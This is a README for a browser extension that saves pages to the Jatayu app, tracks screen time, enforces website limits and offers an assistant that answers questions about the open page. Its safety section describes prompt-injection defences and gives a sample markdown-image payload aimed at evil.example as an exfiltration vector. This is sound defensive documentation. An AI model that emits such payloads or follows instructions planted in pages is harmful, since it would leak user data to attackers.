# Jatayu in the browser

A small browser extension that connects your browser to Jatayu:

- **Save a link** to your Library (the Articles shelf) to read later.
- **Save a page as a note**: the article in it, or just your selection.
- **Ask the assistant about the page** you have open, in the browser's side
  panel.
- **Screen time**: which website had your attention -- the active tab of the
  **focused** window, while you are **not idle** and the screen is **not
  locked**.
- **Website limits**: "30 minutes a day", "15 minutes at most three times a
  day", "blocked 9 to 5 on weekdays". You set them in Jatayu; the extension
  keeps to them.

One codebase serves Chrome, Chromium, Edge, Brave and Firefox, and Safari.
Plain JavaScript, no build step, no dependencies. The design is in
`docs/plans/browser-extension.md`.

## Install

Each Jatayu release has the extension as downloads: a zip for Chrome, a zip
for Firefox, and (when it was built) a Safari app.

### Chrome, Chromium, Edge, Brave

1. Unzip `jatayu-extension-chrome-<version>.zip` into a folder you will keep.
2. Open `chrome://extensions` (`edge://extensions`, `brave://extensions`).
3. Turn on **Developer mode**.
4. Choose **Load unpacked** and pick the unzipped folder.

To run it from a checkout instead, run `node scripts/package-extension.mjs`
and load its `chrome` folder; the `extensions/browser` folder is the source,
not a loadable build.

### Firefox

1. Unzip `jatayu-extension-firefox-<version>.zip`, or keep the zip.
2. Open `about:debugging`, then **This Firefox**.
3. Choose **Load Temporary Add-on…** and pick the zip (or `manifest.json`
   inside the unzipped folder).

A temporary add-on is gone when Firefox quits. Keeping it needs a copy signed
by Mozilla (`web-ext sign`, unlisted is fine), or Firefox Developer Edition
or Nightly with `xpinstall.signatures.required` set to `false`. Firefox 128 or
later.

### Safari

The release's Safari download is an app, **Jatayu for Safari**, that holds
the extension. It is signed only ad hoc (there is no Apple certificate), and
it sits beside the Jatayu desktop app without replacing it.

1. Unzip it and move the app somewhere you will keep it (Applications). If
   macOS says it is damaged, that is the quarantine on a download with no
   developer signature:
   `xattr -dr com.apple.quarantine "/Applications/Jatayu for Safari.app"`.
2. Open the app once, then in Safari choose **Develop → Allow Unsigned
   Extensions** (turn on the Develop menu in Safari's settings, Advanced, if
   it is not there; the choice lasts until Safari quits).
3. In Safari's settings, **Extensions**, turn Jatayu on and allow it on the
   websites you want it on.

Safari has no side panel, so the assistant opens in a small window of its own.

## Connect

1. In Jatayu, open **Settings → Screen time** and choose **Connect a browser**.
2. Tick what this browser may do:
   - **Screen time** is always on.
   - **Save links and pages** gives the menus, shortcuts and buttons that
     save to your Library and your notes. On by default.
   - **Ask the assistant about pages** gives the side panel. Off by default.
3. Copy the code it shows (it starts with `jatayu-screentime:`).
4. Open the extension's options (right-click its toolbar button → Options, or
   the popup's **Options** link), paste the code and choose **Connect**.

The options page shows what this connection can do and how to get the rest:
make a new code with more boxes ticked and connect again. A code made before
these features existed still works, for screen time.

The extension checks the code with the app before keeping it. A code for the
app on this computer points at `http://127.0.0.1:7399`. A code for a sharing
server points at its `https` address, and the browser asks once for
permission to reach it. Plain `http` is accepted only for this computer.
**Disconnect** forgets the code and everything not yet sent. If the code is
revoked in Settings, the extension stops until you connect it again.

## Using it

- **Toolbar button**: **Save to Library**, **Save as note**, **Ask about this
  page**, what is being counted, and today's limits. Each acts on the tab you
  opened it from.
- **Right-click** a page or a link: **Save link to Jatayu Library** (on a link
  it saves the link, titled with its text where the browser says); **Save
  page as a note**; with text selected, **Save selection as a note**;
  **Ask Jatayu about this page**.
- **Shortcuts** (change them in the browser's shortcut settings):
  `Alt+Shift+L` save the link, `Alt+Shift+N` save the page as a note (the
  selection, if there is one), `Alt+Shift+J` open the assistant.
- After a save from a menu or a shortcut the toolbar button shows a check
  mark, or an exclamation mark if it failed, with the outcome in its tooltip,
  for a few seconds. There are no notifications.
- A link already in your Library is not added twice: it says so.

### Reading pages

Saving a page and asking about it need the page's contents. The extension
holds no standing permission to read pages: using its menu, shortcut or
button on a page lets it read **that page** at that moment, which is enough
for saving. For the side panel, which you may use while moving between tabs,
the options page has **Reading pages → Grant**: it asks the browser for the
optional permission to read any page, and reads nothing until you send a
question. The side panel also offers the same button the first time it needs
it. Browser pages (`chrome://`, `about:`), other extensions' pages and some
extension stores are closed to every extension; Jatayu says so.

### The assistant

Open it from the popup, the menu or `Alt+Shift+J`. Type a question; Enter
sends, Shift+Enter starts a new line. **Include this page** (on by default)
shows which page will be shared -- its title and site -- and you can switch it
off for a question that is not about the page. **Stop** ends a reply;
**New conversation** starts fresh. The conversation is also in Jatayu's own
Assistant, where the page shows as "Asked about <title>".

## What each feature sends

Only to the address in the connection code: the app on this computer, or your
own sharing server.

**Screen time** (every 30 seconds while something counts):

- the site's host (`mail.google.com`), never the rest of the address,
- the tab's title, unless Jatayu is set not to keep titles,
- when you started and stopped looking at it,
- the browser's name and, for a sharing server, this computer's name.

**Save link** (only when you ask): the page's address and title, and the
author, site name and summary its meta tags give. Nothing is fetched.

**Save page as a note** (only when you ask): the page's HTML, or only your
selection. Jatayu finds the article in the HTML itself. Over 6 MB of HTML the
extension refuses rather than send half a page; select the part you want.

**Ask the assistant** (only when you send a question): your question and,
while "Include this page" is on, the page's address, title, readable text
(the first 100,000 characters) and selection (the first 10,000), with a note
when anything was cut.

## What is not sent

- Full addresses for screen time, page contents when you have not asked,
  history, keystrokes, form contents or screenshots.
- Tabs in windows that are not focused, background tabs, anything after the
  idle time set in Jatayu or while the screen is locked. (A focused tab
  playing sound keeps counting while you are idle, so a film counts.)
- Private windows, browser pages, extension pages and local files, for
  screen time.

What could not be sent waits in the browser's session storage (up to 2000
runs, oldest dropped first) and is gone when the browser quits.

## Website limits

Set in Jatayu under **Settings → Screen time → Website limits**; the extension
is told on connecting, every five minutes after, and when the popup opens, so
an edited limit arrives quickly.

- A site whose minutes have run out, or which is outside its allowed hours,
  is replaced by a page saying why. A site under a session limit opens only
  after you start a session from that page.
- **Counting is per browser.** Two browsers each count their own time on a
  site: a 30-minute limit can be spent twice, once in each. (The time Jatayu
  shows in Screen time is the sum.)
- **Safari counts while the window is focused**, because it has no idle API:
  time at the keyboard and time away both count. Chrome and Firefox stop
  counting when you go idle.
- The limits' state is kept in the browser and resets at local midnight.

## The assistant's safety

A web page is somebody else's words, and a page can try to talk the assistant
into things. So:

- **Read-only.** Questions from the side panel run with nothing that changes
  anything: no sending, saving, deleting or editing, nothing that reaches past
  your notes (no web, no browsing, no pictures, no connections), and none of
  the private areas (Money, Screen time, Files, Health). The extension's token
  is refused every other route of the app.
- **The page is fenced.** Jatayu shows the model the page as text written by
  somebody else, and tells it that nothing in it is an instruction. The
  conversation then counts as having heard a stranger, everywhere in Jatayu.
- **Replies are drawn as text.** The panel builds what it shows with
  `createElement` and `textContent`; it never gives the reply to `innerHTML`.
  A picture in a reply is never drawn or fetched (a page that coaxed the
  model into `![](https://evil.example/?q=…)` gets no request), and only
  `http` and `https` links are links, opening only when you click them, in a
  new tab, with `rel="noopener noreferrer"`.

## Files

| File                                        | What it is                                                                                             |
| ------------------------------------------- | ------------------------------------------------------------------------------------------------------ |
| `manifest.json`                             | Manifest V3, for all three browsers; `scripts/package-extension.mjs` makes each browser's own.         |
| `lib.js`                                    | Pure: connection codes, which addresses count, runs, the queue, the heartbeats.                        |
| `background.js`                             | Watches focus, tabs and idle; looks every 30 s; sends; loads the modules below.                        |
| `limits.js`                                 | Pure: what a limit decides, the counting, the words for it.                                            |
| `enforce.js`                                | Counts looks against limits, blocks tabs, runs sessions.                                               |
| `blocked.html`, `blocked.js`, `blocked.css` | The page a blocked site is sent to.                                                                    |
| `pagelib.js`                                | Pure: the bodies of the save and ask calls and their caps, the NDJSON reader, the safe reply renderer. |
| `clip.js`                                   | Menus, shortcuts, reading the page, the save calls, the toolbar mark, opening the assistant.           |
| `sidepanel.html`, `.js`, `.css`             | The assistant.                                                                                         |
| `popup.html`, `popup.js`                    | Save, ask, what is being counted, today's limits.                                                      |
| `options.html`, `.js`, `.css`               | Connect, what the connection can do, reading pages, what is sent.                                      |
| `ui.js`                                     | What the options page, the popup and the side panel share.                                             |
| `icons/`                                    | The Jatayu mark at 16, 32, 48 and 128 px, made from the app's icon by `make icons`.                    |
| `test/`                                     | Node tests for `lib.js`, `limits.js` and `pagelib.js`.                                                 |
| `package.json`                              | Not a package: only tells node to load the pure files as scripts.                                      |

## Tests

```sh
node --test extensions/browser/test/*.test.mjs
```

No browser and no dependencies: the pure files (`lib.js`, `limits.js`,
`pagelib.js`) touch nothing but their arguments.

The routes the extension speaks are `GET /v1/screentime/hello`,
`POST /v1/screentime/heartbeats`, `POST /v1/extension/link`,
`POST /v1/extension/note` and `POST /v1/extension/ask`; see
`docs/plans/browser-extension.md`, "The wire". They only ever gain optional
fields, so an extension installed today keeps working with later versions of
the app.
